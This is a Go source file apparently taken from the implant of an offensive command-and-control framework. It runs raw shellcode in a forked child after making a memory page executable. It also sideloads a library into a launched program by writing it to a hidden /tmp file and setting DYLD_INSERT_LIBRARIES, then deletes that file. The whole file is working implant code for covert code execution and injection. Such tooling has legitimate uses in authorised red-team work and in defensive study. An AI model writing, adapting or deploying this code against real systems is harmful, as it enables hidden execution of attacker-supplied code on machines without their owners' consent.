package taskrunner


import (
	"bytes"
	"fmt"
	"strings"
	"sync"

	"log"
	"os"
	"os/exec"
	"runtime"
	"syscall"
	"unsafe"
)

//go:linkname localTaskBeforeFork syscall.runtime_BeforeFork
func localTaskBeforeFork()

//go:linkname localTaskAfterFork syscall.runtime_AfterFork
func localTaskAfterFork()

//go:linkname localTaskAfterForkInChild syscall.runtime_AfterForkInChild
func localTaskAfterForkInChild()

func LocalTask(data []byte, rwxPages bool) error {
	dataAddr := uintptr(unsafe.Pointer(&data[0]))
	page := getPage(dataAddr)
	pageAddr := uintptr(unsafe.Pointer(&page[0]))
	pageLen := uintptr(len(page))
	dataPtr := unsafe.Pointer(&data)
	funcPtr := *(*func())(unsafe.Pointer(&dataPtr))

	runtime.LockOSThread()
	localTaskBeforeFork()
	r0, isChild, errno := syscall.RawSyscall(syscall.SYS_FORK, 0, 0, 0)
	if errno != 0 {
		localTaskAfterFork()
		runtime.UnlockOSThread()
		return errno
	}
	if isChild == 1 {
		localTaskAfterForkInChild()
		for fd := uintptr(3); fd < 1024; fd++ {
			syscall.RawSyscall(syscall.SYS_CLOSE, fd, 0, 0)
		}
		syscall.RawSyscall(syscall.SYS_MPROTECT, pageAddr, pageLen, uintptr(syscall.PROT_READ|syscall.PROT_EXEC))
		funcPtr()
		for {
			syscall.RawSyscall(syscall.SYS_EXIT, 0, 0, 0)
		}
	}
	localTaskAfterFork()
	var ws syscall.WaitStatus
	_, err := syscall.Wait4(int(r0), &ws, 0, nil)
	runtime.UnlockOSThread()
	if err != nil {
		return err
	}
	if ws.Signaled() {
		return fmt.Errorf("shellcode child killed by signal %v", ws.Signal())
	}
	if ws.ExitStatus() != 0 {
		return fmt.Errorf("shellcode child exited %d", ws.ExitStatus())
	}
	return nil
}

func RemoteTask(processID int, data []byte, rwxPages bool) error {
	return nil
}

func Sideload(procName string, procArgs []string, _ uint32, data []byte, args []string, kill bool) (string, error) {
	var (
		stdOut bytes.Buffer
		stdErr bytes.Buffer
		wg     sync.WaitGroup
		cmd    *exec.Cmd
	)
	fdPath := fmt.Sprintf("/tmp/.%s", RandomString(10))
	err := os.WriteFile(fdPath, data, 0755)
	if err != nil {
		return "", err
	}
	env := os.Environ()
	newEnv := []string{
		fmt.Sprintf("LD_PARAMS=%s", strings.Join(args, " ")),
		fmt.Sprintf("DYLD_INSERT_LIBRARIES=%s", fdPath),
	}
	env = append(env, newEnv...)
	if len(procArgs) > 0 {
		cmd = exec.Command(procName, procArgs...)
	} else {
		cmd = exec.Command(procName)
	}
	cmd.Env = env
	cmd.Stdout = &stdOut
	cmd.Stderr = &stdErr
	log.Printf("Starting %s\n", cmd.String())
	wg.Add(1)
	go startAndWait(cmd, &wg)
	wg.Wait()
	os.Remove(fdPath)

	if len(stdErr.Bytes()) > 0 {
		return "", fmt.Errorf("%s", stdErr.String())
	}
	log.Printf("Done, stdout: %s\n", stdOut.String())
	log.Printf("Done, stderr: %s\n", stdErr.String())
	return stdOut.String(), nil
}
